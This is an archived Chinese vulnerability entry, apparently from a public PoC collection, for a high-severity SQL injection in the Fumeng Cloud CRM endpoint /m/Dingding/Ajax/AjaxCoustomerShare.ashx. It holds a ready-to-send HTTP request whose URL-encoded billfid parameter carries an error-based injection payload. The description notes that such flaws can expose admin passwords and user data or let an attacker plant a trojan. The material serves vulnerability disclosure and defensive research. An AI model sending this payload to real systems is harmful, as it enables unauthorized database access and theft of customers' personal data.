---
title: 孚盟云 CRM /m/Dingding/Ajax/AjaxCoustomerShare.ashx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2025-09-26'
poc: Public
language: http
source: https://gobysec.net/updates#Fuma
biupoc_url: https://poc.biu.life/ti/j92pJsmXx-l4Y-uHd6q5yGXWN4Qtjt66B0wS0Q0GCjjxTJwM9yBxc7aXN4_Pmuf9c8aohxbf4EL2EkIYBTNe99gBLG6Fy4SvES9vjg4XOLr5lDiYKAqA1Vy5ZU0
references:
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxCoustomerShare-sqli.html
---

# 孚盟云 CRM /m/Dingding/Ajax/AjaxCoustomerShare.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j92pJsmXx-l4Y-uHd6q5yGXWN4Qtjt66B0wS0Q0GCjjxTJwM9yBxc7aXN4_Pmuf9c8aohxbf4EL2EkIYBTNe99gBLG6Fy4SvES9vjg4XOLr5lDiYKAqA1Vy5ZU0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2025-09-26
- **PoC 状态**：Public

## 描述

上海孚盟软件有限公司是一家专业的外贸SaaS服务和行业解决方案提供商,其旗下产品孚盟云AjaxCoustomerShare.ashx接口存在SQL注入漏洞攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /m/Dingding/Ajax/AjaxCoustomerShare.ashx?method=DeleteEmpID&billfid=%31%27%61%6e%64%20%31%3c%40%40%76%65%72%73%69%6f%6e%2d%2d HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
Priority: u=0, i
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
```

独立文件：[`pocs/2025/2025_孚盟云-crm-m-dingding-ajax-ajaxcoustomershare-ashx-sql-注入漏洞.http`](../../pocs/2025/2025_孚盟云-crm-m-dingding-ajax-ajaxcoustomershare-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fuma
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxCoustomerShare-sqli.html
